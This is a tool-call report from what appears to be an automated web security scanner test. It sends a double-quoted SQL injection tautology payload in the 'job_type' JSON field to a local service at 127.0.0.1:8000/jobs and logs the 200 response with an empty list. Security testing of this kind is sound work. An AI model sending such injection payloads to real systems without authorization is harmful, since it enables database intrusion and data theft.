# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: test_private_double_quote_or_t
- **Call ID**: 3EQeDVPcnUgHfvZXXav4tPaizcS

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Content-Type: application/json
    Content-Length: 38

    {"job_type": "\" OR \"1\"=\"1\" -- "}
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (263 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 37

{"job_type": "\" OR \"1\"=\"1\" -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 163ns, connect: 248.08µs, server: 1.972382ms, total: 2.490643ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:263] saved to /home/djx/yakit-projects/temp/http-request-2538835515.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1084827765.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:25:00 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
